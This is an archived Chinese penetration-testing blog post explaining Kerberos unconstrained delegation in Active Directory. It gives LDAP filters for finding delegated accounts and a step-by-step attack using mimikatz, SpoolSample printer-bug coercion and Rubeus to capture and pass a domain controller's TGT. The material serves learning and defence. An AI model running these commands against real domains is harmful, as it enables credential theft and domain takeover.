---
title: Kerberos协议之非约束委派 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/kerberos-unconstrained-delegation
published_at: '2020-12-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
summary: 域委派 一句话概况，委派就是将域内用户的权限委派给服务账号，使得服务账号能以用户权限开展域内活动。将我的权限给服务账户。
license: 版权归原作者所有
content_hash: sha256:b721ed3b355bcee212f94bca95790c88e17576917610dd394c0e21146ed3e847
---

> **原文标题**：Kerberos协议之非约束委派 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/kerberos-unconstrained-delegation>
> **发布日期**：2020-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Kerberos协议之非约束委派

域委派 一句话概况，委派就是将域内用户的权限委派给服务账号，使得服务账号能以用户权限开展域内活动。将我的权限给服务账户。

Y4er2020年12月12日4 分钟阅读

[#Kerberos](/tags/Kerberos/)

文章目录

[域委派](#域委派)[配置非约束委派](#配置非约束委派)[寻找委派用户](#寻找委派用户)[利用](#利用)[非约束委派+Spooler打印机服务](#非约束委派spooler打印机服务)[参考](#参考)

将我的权限给服务账户

## 域委派

一句话概况，委派就是将域内用户的权限委派给服务账号，使得服务账号能以用户权限开展域内活动。**将我的权限给服务账户**。

需要注意的一点是接受委派的用户只能是服务账户或者计算机用户

一个经典的例子如图

![image.png](./images/01.webp)

jack需要登陆到后台文件服务器，经过Kerberos认证的过程如下：

1. jack以Kerberos协议认证登录，将凭证发送给websvc
2. websvc使用jack的凭证向KDC发起Kerberos申请TGT。
3. KDC检查websvc的委派属性，如果websvc可以委派，则返回可转发的jack的TGT。
4. websvc收到可转发TGT之后，使用该TGT向KDC申请可以访问后台文件服务器的TGS票据。
5. KDC检查websvc的委派属性，如果可以委派，并且权限允许，那么返回jack访问服务的TGS票据。
6. websvc使用jack的服务TGS票据请求后台文件服务器。

贴一个微软的官方流程图

![image.png](./images/02.webp)

## 配置非约束委派

![image.png](./images/03.webp)

`DM$`服务账户配置了非约束委派，那么它可以接受任意用户的委派去请求任意服务。

太过于抽象了，拿租房类比：

1. 任意用户就是租客
2. DM$服务账户是中介
3. 任意服务是房东

租客把自己的钱交给中介，中介拿着钱交给房东申请租房。那么这个过程中，DM$是拥有了任意用户的”钱”(凭证)的。

协议层面讲，用户A委派`DM$`访问WEB服务，那么用户会将TGT缓存在DM的lsass中，DM再模拟这个用户去访问服务。

## 寻找委派用户

1. 当服务账号或者主机被设置为非约束性委派时，其`userAccountControl`属性会包含`TRUSTED_FOR_DELEGATION`
2. 当服务账号或者主机被设置为约束性委派时，其`userAccountControl`属性包含`TRUSTED_TO_AUTH_FOR_DELEGATION`，且`msDS-AllowedToDelegateTo`属性会包含被约束的服务

在adsiedit.msc可以打开ADSI编辑器链接LDAP

![image.png](./images/04.webp)

配置了非约束委派属性的账户增加了一个TRUSTED_TO_AUTH_FOR_DELEGATION的标志位，对应的值是0x80000，也即是524288。

可以用ldap查询筛选。查找域中配置非约束委派的用户：

```
(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=524288))
```

查找域中配置非约束委派的主机：

```
(&(samAccountType=805306369)(userAccountControl:1.2.840.113556.1.4.803:=524288))
```

adfind和ldapsearch都可以查询。

## 利用

环境：DM可委派，DC是域控。

在DC上通过WinRM访问DM

![image.png](./images/05.webp)

此时DM上已经缓存了从DC登录过来的域管的ticket，mimikatz导出

![image.png](./images/06.webp)

ptt就完事了。实战中应该诱使DC访问我们的DM机器。

## 非约束委派+Spooler打印机服务

利用Windows打印系统远程协议（MS-RPRN）中的一种旧的但是默认启用的方法，在该方法中，域用户可以使用MS-RPRN `RpcRemoteFindFirstPrinterChangeNotification(Ex)`方法强制任何运行了Spooler服务的计算机以通过Kerberos或NTLM对攻击者选择的目标进行身份验证。

工具：<https://github.com/leechristensen/SpoolSample>

议题文章地址：<https://www.slideshare.net/harmj0y/derbycon-the-unintended-risks-of-trusting-active-directory>

需要以域用户运行SpoolSample，需要开启Print Spooler服务，该服务默认自启动。

![image.png](./images/07.webp)

```
SpoolSample.exe DC DM
```

使DC强制访问DM认证，同时使用rubeus监听来自DC的4624登录日志

```
Rubeus.exe monitor /interval:1 /filteruser:dc$
```

![image.png](./images/08.webp)

使用Rubues导入base64的ticket

```
.\Rubeus.exe ptt /ticket:base64
```

此时导出的ticket就有DC的TGT了

![image.png](./images/09.webp)

用mimikatz ptt就完事

![image.png](./images/10.webp)

## 参考

1. <https://xz.aliyun.com/t/7217>
2. <https://github.com/leechristensen/SpoolSample>
3. <https://www.cnblogs.com/zpchcbd/p/12939246.html>
4. <https://daiker.gitbook.io/windows-protocol/kerberos/2>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Kerberos协议之约束委派**](/posts/kerberos-constrained-delegation/)

[下一篇 →**Kerberos协议之Kerberoasting和SPN**](/posts/kerberos-kerberoasting-spn/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月22日3 分钟阅读

## [Kerberos Bronze Bit Attack 绕过约束委派限制](/posts/kerberos-bronze-bit-attack/)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-bronze-bit-attack/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日3 分钟阅读

## [XXE到域控复现(基于资源的约束委派)](/posts/xxe-to-dc-replay/)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

[#Kerberos](/tags/Kerberos/)

[→](/posts/xxe-to-dc-replay/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)
